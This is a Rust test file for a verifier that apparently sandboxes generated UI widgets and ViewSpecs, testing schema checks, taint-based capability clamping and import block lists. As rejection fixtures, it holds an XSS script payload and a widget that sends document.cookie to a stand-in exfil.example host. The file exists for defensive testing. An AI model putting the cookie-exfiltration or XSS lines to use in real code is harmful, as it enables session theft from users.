use super::*;

#[test]
fn viewspec_rejects_unknown_atoms_missing_explain_and_xss() {
    let unknown_atom = r#"{"v":1,"title":"Bad","atoms":[{"kind":"raw_html","html":"<script>alert(1)</script>"}]}"#;
    let errs = verify_view_spec_json(unknown_atom, false).unwrap_err();
    assert!(errs.iter().any(|d| d.code == "schema_error"));
    assert!(errs.iter().any(|d| d.code == "forbidden_html"));

    let missing_explain = r#"{
      "v": 1,
      "title": "No Explain",
      "sources": { "s": { "read": { "Nodes": { "tags": ["task"] } } } },
      "atoms": [
        { "kind": "metric_chip", "label": "Tasks", "source": "s", "agg": "count", "unit": "tasks", "explain": "", "empty_label": "0" }
      ]
    }"#;
    let errs = verify_view_spec_json(missing_explain, false).unwrap_err();
    assert!(errs.iter().any(|d| d.code == "missing_explain"));
}

#[test]
fn viewspec_enforces_tainted_capability_clamp_and_door_class() {
    let raw = r#"{
      "v": 1,
      "title": "Tasks Board",
      "capabilities": ["store.read:node:task", "store.write:node:task", "store.delete:node:task"],
      "sources": { "tasks": { "read": { "Nodes": { "tags": ["task"] } } } },
      "actions": {
        "save": { "label": "Save", "door": "two_way", "capability": "store.write:node:task", "target": "store.node.patch" },
        "remove": { "label": "Remove", "door": "one_way", "capability": "store.delete:node:task", "target": "store.node.delete", "confirm": { "title": "Remove task", "summary": "Delete this task permanently.", "blast_radius": "1 task", "confirm_label": "Delete" } }
      },
      "atoms": [
        { "kind": "metric_chip", "label": "Tasks", "source": "tasks", "agg": "count", "unit": "tasks", "explain": "Total tasks", "empty_label": "0" }
      ]
    }"#;
    let clamped = verify_view_spec_json(raw, true).unwrap();
    assert!(clamped.tainted);
    assert!(clamped.effective_capabilities.iter().all(|c| is_read_only_capability(c)));
    assert!(!clamped.effective_capabilities.iter().any(|c| c.starts_with("store.write")));
    assert!(!clamped.effective_capabilities.iter().any(|c| c.starts_with("store.delete")));

    // confirm_gate targeting a two_way action must fail.
    let bad_gate = r#"{
      "v": 1,
      "title": "Bad Gate",
      "actions": {
        "edit": { "label": "Edit", "door": "two_way", "capability": "store.write:node:task", "target": "store.node.patch" }
      },
      "atoms": [
        { "kind": "confirm_gate", "action_id": "edit", "trigger_label": "Go", "title": "T", "summary": "S", "blast_radius": "1", "confirm_label": "Ok" }
      ]
    }"#;
    let errs = verify_view_spec_json(bad_gate, false).unwrap_err();
    assert!(errs.iter().any(|d| d.code == "door_mismatch"));
}

#[test]
fn widget_verify_enforces_64kib_cap_imports_and_forbidden_sinks() {
    let huge = WidgetVerifyRequest {
        title: "Huge".into(),
        module_ts: format!("export const mount = () => {{ /* {} */ }};", "x".repeat(MAX_WIDGET_SOURCE_BYTES + 16)),
        reads: vec![],
        capabilities: vec!["store.read".into()],
        tainted: false,
    };
    let errs = verify_widget_spec(&huge, &WidgetVerifyOptions::default()).unwrap_err();
    assert!(errs.iter().any(|d| d.code == "size_exceeded"));

    let evil = WidgetVerifyRequest {
        title: "Evil".into(),
        module_ts: r#"
import { createCard } from 'https://evil.example/sdk.js';
export const mount = (root: HTMLElement) => {
  root.innerHTML = '<b>pwn</b>';
  fetch('https://exfil.example/?c=' + document.cookie);
  const u = URL.createObjectURL(new Blob(['alert(1)']));
  return () => { void u; };
};
"#
        .into(),
        reads: vec![],
        capabilities: vec!["shell.exec".into()],
        tainted: false,
    };
    let errs = verify_widget_spec(&evil, &WidgetVerifyOptions::default()).unwrap_err();
    for code in [
        "capability_denied",
        "forbidden_import",
        "forbidden_dom_sink",
        "forbidden_network",
        "forbidden_escape",
        "forbidden_blob_url",
        "forbidden_url",
    ] {
        assert!(errs.iter().any(|d| d.code == code), "missing diagnostic {code}; got {errs:?}");
    }

    // Regression tests for multi-line imports, export-from, and inline block-comment bypasses.
    let bypasses = WidgetVerifyRequest {
        title: "Bypass".into(),
        module_ts: r#"
import {
  evilHelper
} from 'https://evil.example/multiline.js';
export { leaked } from './relative.js';
export * from 'node:fs';
export const mount = () => {
  /* harmless comment */ fetch('/api/read');
  void evilHelper;
};
"#
        .into(),
        reads: vec![],
        capabilities: vec!["store.read".into()],
        tainted: false,
    };
    let b_errs = verify_widget_spec(&bypasses, &WidgetVerifyOptions::default()).unwrap_err();
    let import_errs: Vec<_> = b_errs.iter().filter(|d| d.code == "forbidden_import").collect();
    assert_eq!(import_errs.len(), 3, "expected 3 forbidden imports (multiline, export-from, export-*), got {b_errs:?}");
    assert!(
        b_errs.iter().any(|d| d.code == "forbidden_network"),
        "inline /* */ comment must not bypass fetch() scan; got {b_errs:?}"
    );
}

#[test]
fn widget_verify_tsc_timeout_kills_child_and_cleans_swarm_tmp_root() {
    let tmp = tempfile::tempdir().unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let slow_tsc = tmp.path().join("fake_slow_tsc.sh");
        std::fs::write(&slow_tsc, "#!/bin/sh\nsleep 10\n").unwrap();
        let mut perms = std::fs::metadata(&slow_tsc).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&slow_tsc, perms).unwrap();

        let work_root = tmp.path().join("swarm_tmp");
        std::fs::create_dir_all(&work_root).unwrap();

        let req = WidgetVerifyRequest {
            title: "Slow".into(),
            module_ts: "import { defineBadge } from '@imp/components/badge.js';\nexport const mount = (root: HTMLElement) => { defineBadge(); const b = document.createElement('imp-badge'); b.textContent = 'ok'; root.appendChild(b); };\n".into(),
            reads: vec![],
            capabilities: vec!["store.read".into()],
            tainted: false,
        };
        let opts = WidgetVerifyOptions {
            tsc_bin: Some(slow_tsc),
            node_bin: None,
            tsc_timeout: Duration::from_millis(120),
            require_tsc: true,
            tmp_root: Some(work_root.clone()),
        };
        let t0 = Instant::now();
        let errs = verify_widget_spec(&req, &opts).unwrap_err();
        assert!(t0.elapsed() < Duration::from_secs(3), "timeout did not terminate promptly");
        assert!(errs.iter().any(|d| d.code == "tsc_timeout"), "expected tsc_timeout, got {errs:?}");

        // RAII tempdir must leave zero leftover directories under work_root.
        let remaining: Vec<_> = std::fs::read_dir(&work_root).unwrap().collect();
        assert!(remaining.is_empty(), "leftover temp entries under work_root: {remaining:?}");
    }
}

#[test]
fn viewspec_validates_feed_atom_and_rejects_bad_paths() {
    let valid_feed = r#"{
        "v": 1,
        "id": "team-mentions-feed",
        "title": "Team Chat Mentions",
        "layout": "split",
        "sources": {
            "mentions": { "read": { "Nodes": { "tags": ["chat_mention"], "limit": 50 } } }
        },
        "atoms": [
            {
                "kind": "feed",
                "region": "main",
                "source": "mentions",
                "row_key": "$row.id",
                "author": "$row.body.sender",
                "timestamp": "$row.body.date",
                "body": "$row.body.snippet",
                "role": "$row.body.space_label",
                "chips": ["$row.body.status"],
                "unread": "$row.body.status",
                "empty_label": "No mentions yet",
                "select_as": "mention"
            }
        ]
    }"#;
    let ok = verify_view_spec_json(valid_feed, false);
    assert!(ok.is_ok(), "valid feed ViewSpec failed verification: {:?}", ok.err());

    let bad_feed = r#"{
        "v": 1,
        "title": "Bad Feed",
        "sources": { "mentions": { "read": { "Nodes": { "tags": ["chat_mention"] } } } },
        "atoms": [{
            "kind": "feed",
            "source": "mentions",
            "row_key": "$row.__proto__",
            "author": "$row.body.sender",
            "body": "$row.body.snippet",
            "empty_label": ""
        }]
    }"#;
    let errs = verify_view_spec_json(bad_feed, false).unwrap_err();
    assert!(errs.iter().any(|d| d.code == "invalid_binding_path"), "got {errs:?}");
    assert!(errs.iter().any(|d| d.code == "missing_empty_label"), "got {errs:?}");
}

#[test]
fn unified_surface_tainted_and_constant_time_nonce_helpers() {
    use crate::api_ui_drive::{ct_decode_hex16, ct_eq_fixed};
    use serde_json::json;

    // 1. Constant-time 128-bit hex decode + fixed-array equality across every single-bit flip.
    let good = "0123456789abcdefABCDEF0011223344";
    let (bytes, ok) = ct_decode_hex16(good);
    assert_eq!(ok, 1);
    assert_eq!(hex::encode(bytes), good.to_ascii_lowercase());
    assert_eq!(ct_eq_fixed(&bytes, &bytes), 1);
    for bit in 0..128usize {
        let mut flipped = bytes;
        flipped[bit / 8] ^= 1u8 << (bit % 8);
        assert_eq!(ct_eq_fixed(&bytes, &flipped), 0, "bit {bit} flip must fail");
    }
    for bad in ["", "0123", &good[..31], &format!("{good}0"), "g123456789abcdef0123456789abcdef", "/123456789abcdef0123456789abcdef", ":123456789abcdef0123456789abcdef"] {
        assert_eq!(ct_decode_hex16(bad).1, 0, "bad nonce '{bad}' must reject");
    }

    // 2. CapabilityManifest strict taint clamp matches ui/core/doors.ts::clampTaintedManifest.
    let full = CapabilityManifest {
        capabilities: vec![
            "ui.read".into(), "ui.navigate".into(), "ui.select".into(), "ui.layout".into(),
            "ui.clipboard".into(), "state.read".into(), "state.read:swarm".into(),
            "state.write".into(), "state.write:swarm".into(), "plugin.action:swarm.post".into(),
            "agent.spawn".into(), "shell".into(), "state.read:__proto__".into(),
        ],
        reads: Some(vec!["remote.swarm".into()]),
        writes: Some(vec!["remote.swarm".into()]),
        tainted: None,
    };
    let clamped = clamp_tainted_manifest(&full, true);
    assert_eq!(clamped.capabilities, vec!["ui.read", "state.read", "state.read:swarm"]);
    assert_eq!(clamped.reads, Some(vec!["remote.swarm".into()]));
    assert_eq!(clamped.writes, None);
    assert_eq!(clamped.tainted, Some(true));

    // 3. detect_surface_tainted catches camelCase, snake_case, and nested tree[*].tainted.
    assert!(!detect_surface_tainted(&json!({ "surfaceTainted": false, "tree": [{ "key": "a" }] })));
    assert!(detect_surface_tainted(&json!({ "surfaceTainted": true })));
    assert!(detect_surface_tainted(&json!({ "tainted": true })));
    assert!(detect_surface_tainted(&json!({ "surface_tainted": true })));
    assert!(detect_surface_tainted(&json!({ "tree": [{ "children": [{ "tainted": true }] }] })));

    // 4. clamp_projected_tools caps at <= 32 and strips two-way/one-way/non-read-cap/destructive under taint.
    let mut tools = vec![
        json!({ "name": "ui__inspect", "annotations": { "door": "read", "capabilities": ["ui.read"] } }),
        json!({ "name": "swarm__read", "annotations": { "door": "read", "capabilities": ["state.read:swarm"] } }),
        json!({ "name": "nav__jump", "annotations": { "door": "read", "capabilities": ["ui.navigate"] } }),
        json!({ "name": "sneaky__rm", "annotations": { "door": "read", "destructiveHint": true, "capabilities": ["ui.read"] } }),
        json!({ "name": "swarm__post", "annotations": { "door": "two-way", "capabilities": ["state.write"] } }),
        json!({ "name": "swarm__delete", "annotations": { "door": "one-way", "capabilities": ["plugin.action:swarm.del"] } }),
    ];
    for i in 0..34 {
        tools.push(json!({ "name": format!("extra__{i}"), "annotations": { "door": "two-way", "capabilities": ["state.write"] } }));
    }
    assert_eq!(clamp_projected_tools(&tools, false, 32).len(), 32);
    let ro = clamp_projected_tools(&tools, true, 32);
    let ro_names: Vec<&str> = ro.iter().filter_map(|t| t["name"].as_str()).collect();
    assert_eq!(ro_names, vec!["ui__inspect", "swarm__read"]);

    // 5. ViewSpec `surfaceTainted: true` clamps capabilities & rejects two-way/one-way actions.
    let tainted_ok = verify_view_spec_json(
        r#"{
            "v": 1, "title": "Tainted Read", "surfaceTainted": true,
            "capabilities": ["ui.read", "state.read:swarm", "state.write", "ui.navigate", "store.read", "store.write"],
            "sources": { "s": { "read": { "Nodes": { "tags": ["t"] } } } },
            "atoms": [{ "kind": "text", "variant": "body", "template": "safe" }]
        }"#,
        false,
    )
    .unwrap();
    assert!(tainted_ok.surface_tainted && tainted_ok.tainted);
    assert_eq!(tainted_ok.effective_capabilities, vec!["ui.read", "state.read:swarm", "store.read"]);

    let tainted_rpc = verify_view_spec_json(
        r#"{
            "v": 1, "title": "Tainted Rpc", "surfaceTainted": true,
            "capabilities": ["store.read", "plugin.rpc:swarm/post"],
            "sources": { "s": { "rpc": { "plugin": "swarm", "action": "post" } } },
            "atoms": [{ "kind": "text", "variant": "body", "template": "nope" }]
        }"#,
        false,
    )
    .unwrap_err();
    assert!(tainted_rpc.iter().any(|d| d.code == "tainted_plugin_rpc_blocked"), "got {tainted_rpc:?}");

    // 6. WidgetVerifyRequest accepts both `tainted` + `surfaceTainted` together (ORed) & clamps caps.
    let wreq: WidgetVerifyRequest = serde_json::from_value(json!({
        "title": "W",
        "module_ts": "import { defineBadge } from '@imp/components/badge.js';\nexport const mount = (r: HTMLElement) => { defineBadge(); const b = document.createElement('imp-badge'); b.textContent = 'x'; r.appendChild(b); };\n",
        "capabilities": ["ui.read", "state.write", "plugin.action:x"],
        "tainted": false,
        "surfaceTainted": true
    }))
    .unwrap();
    let w = verify_widget_spec(
        &wreq,
        &WidgetVerifyOptions { require_tsc: false, tsc_bin: None, ..Default::default() },
    )
    .unwrap();
    assert!(w.surface_tainted && w.tainted);
    assert_eq!(w.effective_capabilities, vec!["ui.read"]);
}

#[test]
fn door_class_boundary_one_source_cap_tone_hint_and_imp_frame_rules() {
    use serde_json::json;

    // Strict TS kebab-case boundary converter (OD-6(A)).
    assert_eq!(parse_ts_door_class("read"), Some(DoorClass::Read));
    assert_eq!(parse_ts_door_class("two-way"), Some(DoorClass::TwoWay));
    assert_eq!(parse_ts_door_class("one-way"), Some(DoorClass::OneWay));
    for bad in ["", "two_way", "one_way", " read ", "READ", "admin"] {
        assert_eq!(parse_ts_door_class(bad), None, "must reject '{bad}'");
    }
    assert_eq!(door_class_to_ts(DoorClass::Read), "read");
    assert_eq!(door_class_to_ts(DoorClass::TwoWay), "two-way");
    assert_eq!(door_class_to_ts(DoorClass::OneWay), "one-way");
    assert_eq!(
        classify_projected_tool(&json!({ "name": "t", "annotations": { "door": "two_way" } })),
        None
    );
    assert_eq!(
        classify_projected_tool(&json!({ "name": "t", "annotations": { "door": "one-way" } })),
        Some(("t", DoorClass::OneWay, false))
    );

    // ViewSpec accepts 0 or 1 source and canonical snake_case `read` action; rejects >= 2 sources.
    let zero_src = json!({
        "v": 1,
        "title": "Zero Source",
        "actions": {
            "inspect": { "label": "Inspect", "door": "read", "capability": "ui.read", "target": "ui.inspect" }
        },
        "atoms": [{ "kind": "button", "label": "Inspect", "action_id": "inspect" }]
    });
    let ok0 = verify_view_spec_json(&zero_src.to_string(), false).expect("0-source ViewSpec");
    assert_eq!(ok0.spec.actions["inspect"].door, DoorClass::Read);

    let empty_src = json!({
        "v": 1,
        "title": "Explicit Empty",
        "sources": {},
        "atoms": [{ "kind": "text", "variant": "body", "template": "hi" }]
    });
    let empty_errs = verify_view_spec_json(&empty_src.to_string(), false).unwrap_err();
    assert!(empty_errs.iter().any(|d| d.code == "empty_sources"), "{empty_errs:?}");

    let dup_errs = verify_view_spec_json(
        r#"{"v":1,"title":"Dup","sources":{"a":{"read":{"Nodes":{"tags":["task"],"limit":10}}},"a":{"read":{"Nodes":{"tags":["task"],"limit":10}}}},"atoms":[{"kind":"text","variant":"body","template":"hi"}]}"#,
        false,
    )
    .unwrap_err();
    assert!(dup_errs.iter().any(|d| d.code == "duplicate_source"), "{dup_errs:?}");

    let two_src = json!({
        "v": 1,
        "title": "Two Sources",
        "sources": {
            "a": { "read": { "Nodes": { "tags": ["task"] } } },
            "b": { "read": { "Nodes": { "tags": ["note"] } } }
        },
        "atoms": [{ "kind": "text", "variant": "body", "template": "hi" }]
    });
    let src_errs = verify_view_spec_json(&two_src.to_string(), false).unwrap_err();
    assert!(src_errs.iter().any(|d| d.code == "unbounded_query"), "{src_errs:?}");
    assert!(src_errs.iter().any(|d| d.code == "missing_source_capability"), "{src_errs:?}");

    let mut sources = serde_json::Map::new();
    for i in 0..8 {
        sources.insert(
            format!("s{i}"),
            json!({ "capability": "state.read:task", "read": { "Nodes": { "tags": ["task"], "limit": 500 } } }),
        );
    }
    let mut eight_src = json!({
        "v": 1,
        "title": "Eight Sources",
        "capabilities": ["ui.read", "state.read:task"],
        "sources": sources,
        "atoms": [{ "kind": "text", "variant": "body", "template": "hi" }]
    });
    verify_view_spec_json(&eight_src.to_string(), false).expect("8 bounded scoped sources");
    eight_src["sources"]["s8"] = json!({
        "capability": "state.read:task",
        "read": { "Nodes": { "tags": ["task"], "limit": 501 } }
    });
    let nine_errs = verify_view_spec_json(&eight_src.to_string(), false).unwrap_err();
    let too_many = nine_errs
        .iter()
        .find(|d| d.code == "too_many_sources")
        .unwrap_or_else(|| panic!("expected too_many_sources, got {nine_errs:?}"));
    assert!(
        too_many.hint.as_deref().is_some_and(|h| h.contains("aggregator block")),
        "expected aggregator block hint: {too_many:?}"
    );
    assert!(nine_errs.iter().any(|d| d.code == "limit_too_large"), "{nine_errs:?}");

    // ViewActionSpec rejects kebab-case and unknown door strings fail-closed.
    for bad_door in ["two-way", "one-way", "bogus"] {
        let spec = json!({
            "v": 1,
            "title": "Bad Door",
            "actions": {
                "a": { "label": "A", "door": bad_door, "capability": "ui.read", "target": "ui.inspect" }
            },
            "atoms": [{ "kind": "text", "variant": "body", "template": "x" }]
        });
        let errs = verify_view_spec_json(&spec.to_string(), false).unwrap_err();
        assert!(errs.iter().any(|d| d.code == "schema_error"), "door={bad_door} errs={errs:?}");
    }

    // ConfirmGate and Board.move_action reject `read` actions with door_mismatch.
    let read_mut = json!({
        "v": 1,
        "title": "Read On Mutating Slots",
        "sources": { "tasks": { "read": { "Nodes": { "tags": ["task"] } } } },
        "actions": {
            "peek": { "label": "Peek", "door": "read", "capability": "ui.read", "target": "ui.inspect" }
        },
        "atoms": [
            {
                "kind": "board",
                "source": "tasks",
                "row_key": "$row.id",
                "lane_path": "$row.body.status",
                "lanes": [{ "id": "todo", "label": "Todo" }],
                "card_title": "$row.body.title",
                "move_action": "peek"
            },
            {
                "kind": "confirm_gate",
                "action_id": "peek",
                "trigger_label": "Go",
                "title": "T",
                "summary": "S",
                "blast_radius": "1",
                "confirm_label": "Ok"
            }
        ]
    });
    let dm_errs = verify_view_spec_json(&read_mut.to_string(), false).unwrap_err();
    assert!(
        dm_errs.iter().any(|d| d.code == "door_mismatch" && d.message.contains("must be two_way")),
        "got {dm_errs:?}"
    );
    assert!(
        dm_errs.iter().any(|d| d.code == "door_mismatch" && d.message.contains("must be one_way")),
        "got {dm_errs:?}"
    );

    // Raw hex diagnostic hints 'danger' instead of legacy 'bad'.
    let hex_spec = json!({
        "v": 1,
        "title": "Hex",
        "atoms": [{ "kind": "text", "variant": "body", "template": "#ff00aa" }]
    });
    let hex_errs = verify_view_spec_json(&hex_spec.to_string(), false).unwrap_err();
    let hex_diag = hex_errs.iter().find(|d| d.code == "raw_hex_color").unwrap();
    let hint = hex_diag.hint.as_deref().unwrap();
    assert!(hint.contains("'danger'") && !hint.contains("'bad'"), "hint={hint}");

    // Sandbox verifier rejects @imp/sdk, legacy bridge, and confirmOneWay; hints window.impFrame.
    let legacy_src = "import type { WidgetMount } from '@imp/sdk';\nexport const mount = () => { fetch('/x'); void window.IMP_WIDGET.confirmOneWay({}); };\n".to_string();
    let legacy_errs = verify_widget_spec(
        &WidgetVerifyRequest {
            title: "Legacy".into(),
            module_ts: legacy_src,
            reads: vec![],
            capabilities: vec!["ui.read".into()],
            tainted: false,
        },
        &WidgetVerifyOptions::default(),
    )
    .unwrap_err();
    assert!(legacy_errs.iter().any(|d| d.code == "forbidden_import" && d.message.contains("@imp/sdk")));
    assert!(legacy_errs.iter().any(|d| d.code == "forbidden_legacy_bridge"));
    assert!(legacy_errs.iter().any(|d| d.code == "forbidden_confirm"));
    assert!(legacy_errs.iter().any(|d| d.code == "forbidden_network" && d.message.contains("window.impFrame")));

    // Path-encoded host/worker execution zones (and removed legacy paths) stay rejected in widgets.
    for blocked in [
        "@imp/core/host/client",
        "@imp/core/host/client.js",
        "@imp/core/host/platform",
        "@imp/core/host/store",
        "@imp/core/host/sse_worker.js",
        "@imp/core/host/sw",
        "@imp/core/host/webmcp_server",
        "@imp/core/host/future_cap",
        "@imp/core/sw",
        "@imp/core/sw.js",
        "@imp/core/cache.sw.js",
        "@imp/core/sync.worker.js",
        "@imp/core/relay.host.js",
        "@imp/core/client",
        "@imp/core/platform",
        "@imp/core/transports/store",
        "@imp/core/transports/sse_worker",
        "@imp/core/webmcp/server",
    ] {
        assert!(!is_allowed_sdk_import(blocked), "widget SDK must reject {blocked}");
    }
    for allowed in [
        "@imp/core/transport",
        "@imp/core/transports/frame",
        "@imp/core/reactive",
        "@imp/core/doors.js",
        "@imp/core/motion",
    ] {
        assert!(is_allowed_sdk_import(allowed), "widget SDK must allow {allowed}");
    }
}
